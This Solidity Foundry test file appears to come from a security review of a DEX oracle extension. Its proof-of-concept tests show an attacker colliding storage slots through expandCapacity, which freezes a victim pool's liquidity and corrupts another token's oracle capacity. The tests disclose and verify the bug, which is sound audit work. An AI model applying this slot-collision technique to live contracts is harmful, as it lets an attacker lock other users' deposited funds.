// SPDX-License-Identifier: UNLICENSED
pragma solidity >=0.8.30;

// Prover 1: Oracle slot-collision seen items (A-S04 reverse direction, B-S09 capacity inherited from slot `token`).

import {Test, stdError} from "forge-std/Test.sol";
import {Core} from "../../../src/Core.sol";
import {ICore} from "../../../src/interfaces/ICore.sol";
import {Oracle} from "../../../src/extensions/Oracle.sol";
import {IOracle} from "../../../src/interfaces/extensions/IOracle.sol";
import {Positions} from "../../../src/Positions.sol";
import {Router} from "../../../src/Router.sol";
import {PoolKey} from "../../../src/types/poolKey.sol";
import {SqrtRatio} from "../../../src/types/sqrtRatio.sol";
import {Counts} from "../../../src/types/counts.sol";
import {OracleLib} from "../../../src/libraries/OracleLib.sol";
import {MIN_TICK, MAX_TICK} from "../../../src/math/constants.sol";
import {AToken} from "../A/ABase.sol";

contract P1OracleTest is Test {
    using OracleLib for IOracle;

    Core core;
    Oracle oracle;
    Positions positions;
    Router router;
    // X has 40 leading zero bits; B = (X << 32) | 2, so Counts slot of B == snapshot slot 2 of X
    address constant X = address(0x0000000000ABcdeF0123456789aBcdeF01234567);
    address B;
    address lp = makeAddr("lp");
    address attacker = makeAddr("attacker");
    uint256 T0 = 1 << 20;

    function setUp() public {
        vm.warp(T0);
        core = new Core();
        address oracleAddr = address(uint160(0x51) << 152 | uint160(0x9999));
        deployCodeTo("src/extensions/Oracle.sol:Oracle", abi.encode(core), oracleAddr);
        oracle = Oracle(oracleAddr);
        positions = new Positions(core, address(this), 0, 0);
        router = new Router(core);
        B = address(uint160((uint256(uint160(X)) << 32) | 2));
        deployCodeTo("test/review/A/ABase.sol:AToken", "", X);
        deployCodeTo("test/review/A/ABase.sol:AToken", "", B);
        address[2] memory toks = [X, B];
        for (uint256 i; i < 2; i++) {
            AToken(toks[i]).mint(lp, 1e30);
            AToken(toks[i]).mint(attacker, 1e30);
            vm.prank(lp);
            AToken(toks[i]).approve(address(positions), type(uint256).max);
            vm.prank(attacker);
            AToken(toks[i]).approve(address(router), type(uint256).max);
        }
        vm.deal(lp, 1000 ether);
        vm.deal(attacker, 1000 ether);
    }

    // A-S04: the Counts slot of token B is snapshot slot (B & 0xffffffff) of X = B >> 32. Anyone can write it with
    // expandCapacity(X, (B & 0xffffffff) + 1). After that B's oracle pool cannot be swapped in or withdrawn from.
    function test_AS04_reverseCollisionFreezesVictimPool() public {
        PoolKey memory keyB = oracle.getPoolKey(B);
        core.initializePool(keyB, 0);
        vm.prank(lp);
        (uint256 id, uint128 liq, uint128 d0, uint128 d1) = positions.mintAndDeposit{value: 10 ether}(keyB, MIN_TICK, MAX_TICK, 10 ether, 10 ether, 0);
        emit log_named_uint("LP deposited ETH", d0);
        emit log_named_uint("LP deposited B", d1);
        assertEq(IOracle(address(oracle)).counts(B).count(), 1);

        vm.warp(T0 + 100);
        vm.prank(attacker);
        oracle.expandCapacity(X, 3); // writes slots X<<32|0, |1, |2 == B

        Counts c = IOracle(address(oracle)).counts(B);
        assertEq(Counts.unwrap(c), bytes32(uint256(1)), "B's Counts overwritten with 1");
        assertEq(c.count(), 0);
        assertEq(IOracle(address(oracle)).getEarliestSnapshotTimestamp(B), type(uint256).max, "oracle reports no data");

        // every liquidity change and swap on B's pool now panics in maybeInsertSnapshot (index % count, count == 0)
        vm.prank(lp);
        vm.expectRevert(stdError.divisionError);
        positions.withdraw(id, keyB, MIN_TICK, MAX_TICK, liq);

        vm.prank(attacker);
        vm.expectRevert(stdError.divisionError);
        router.swap{value: 1 ether}(keyB, false, int128(1 ether), SqrtRatio.wrap(0), 0, type(int256).min);

        (,, uint128 p0, uint128 p1,) = positions.getPositionFeesAndLiquidity(id, keyB, MIN_TICK, MAX_TICK);
        emit log_named_uint("LP principal ETH frozen", p0);
        emit log_named_uint("LP principal B frozen", p1);
        assertGt(p0, 9 ether);
    }

    // B-S09: a new oracle token's capacity is taken from whatever word is at slot `token`. When X's snapshot 2
    // lives there, B starts with a garbage capacity although nobody called expandCapacity(B).
    function test_BS09_capacityInheritedFromForeignSnapshot() public {
        PoolKey memory keyX = oracle.getPoolKey(X);
        core.initializePool(keyX, 0);
        oracle.expandCapacity(X, 3);
        vm.startPrank(lp);
        vm.warp(T0 + 100);
        positions.mintAndDeposit{value: 1000}(keyX, MIN_TICK, MAX_TICK, 1000, 1000, 0); // snapshot 1
        vm.warp(T0 + 200);
        positions.mintAndDeposit{value: 1000}(keyX, MIN_TICK, MAX_TICK, 1000, 1000, 0); // snapshot 2 -> slot B
        vm.stopPrank();
        bytes32 word = vm.load(address(oracle), bytes32(uint256(uint160(B))));
        assertTrue(word != bytes32(uint256(1)), "slot B holds X's snapshot 2");

        PoolKey memory keyB = oracle.getPoolKey(B);
        core.initializePool(keyB, 0);
        uint32 cap = IOracle(address(oracle)).counts(B).capacity();
        emit log_named_uint("capacity of B without any expandCapacity(B)", cap);
        assertGt(cap, 1, "B inherits a capacity from X's snapshot bits");
    }
}
